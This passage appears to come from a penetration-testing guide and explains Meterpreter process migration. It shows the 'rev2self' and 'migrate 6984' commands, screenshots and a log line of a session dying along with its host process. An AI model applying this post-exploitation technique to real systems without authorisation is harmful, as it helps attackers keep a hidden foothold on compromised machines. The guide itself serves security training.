If necessary, we can first return to our initial context.

{% code overflow="wrap" %}
```bash
rev2self
```
{% endcode %}

We then launch the migration to the targeted PID.

{% code overflow="wrap" %}
```bash
migrate 6984
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3324).png" alt=""><figcaption></figcaption></figure>

The limit remains simple: if the process dies, the migrated session also falls.

> 172.16.0.10 - Meterpreter session 1 closed. Reason: Died

<figure><img src="../../.gitbook/assets/image (3325).png" alt="" width="547"><figcaption></figcaption></figure>
